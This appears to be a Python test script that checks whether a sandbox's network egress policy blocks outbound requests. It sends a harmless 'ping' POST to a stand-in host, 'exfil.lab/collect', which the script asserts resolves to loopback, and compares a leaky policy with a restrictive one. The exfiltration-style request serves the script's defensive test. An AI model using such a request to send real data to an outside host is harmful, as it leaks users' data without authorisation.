"""Compare two egress policies using a fixed, harmless loopback request."""
import json
import os
from http.server import HTTPServer
from pathlib import Path
import socket
import subprocess
import sys
from threading import Thread
from urllib.error import HTTPError
from urllib.request import urlopen

from listener import Log

if sys.argv[1:] == ["client"]:
    try:
        with urlopen("http://exfil.lab:8099/collect", data=b"ping", timeout=5) as response:
            print(f"HTTP {response.status}", flush=True)
    except HTTPError as exc:
        print(f"HTTP {exc.code}: {exc.read(512).decode().strip()}", flush=True)
    sys.exit(0)


class Capture(Log):
    def _log(self):
        length = int(self.headers.get("Content-Length", "0"))
        data = self.rfile.read(length).decode()
        self.server.entries.append({"method": self.command, "path": self.path, "body": data})
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    do_POST = _log


config = sys.argv[1]
assert config in {"srt-leaky.json", "srt-allow.json"}, config
assert socket.gethostbyname("exfil.lab") == "127.0.0.1"
with HTTPServer(("127.0.0.1", 8099), Capture) as server:
    server.entries = []
    worker = Thread(target=server.serve_forever)
    worker.start()
    try:
        env = dict(os.environ, no_proxy="", NO_PROXY="")
        cmd = ["srt", "--settings", config, "--", sys.executable, str(Path(__file__).resolve()), "client"]
        result = subprocess.run(cmd, env=env, capture_output=True, text=True, timeout=20)
        expected = 200 if config == "srt-leaky.json" else 403
        print(f"settings={config}", flush=True)
        print(result.stdout, end="", flush=True)
        if result.stderr:
            print(result.stderr.rstrip(), file=sys.stderr, flush=True)
        print(f"exit={result.returncode}", flush=True)
        print(f"listener count={len(server.entries)}", flush=True)
        for entry in server.entries:
            print("LISTENER " + json.dumps(entry), flush=True)
        assert result.returncode == 0 and f"HTTP {expected}" in result.stdout
        assert server.entries == ([{"method": "POST", "path": "/collect", "body": "ping"}] if expected == 200 else [])
    finally:
        server.shutdown()
        worker.join()
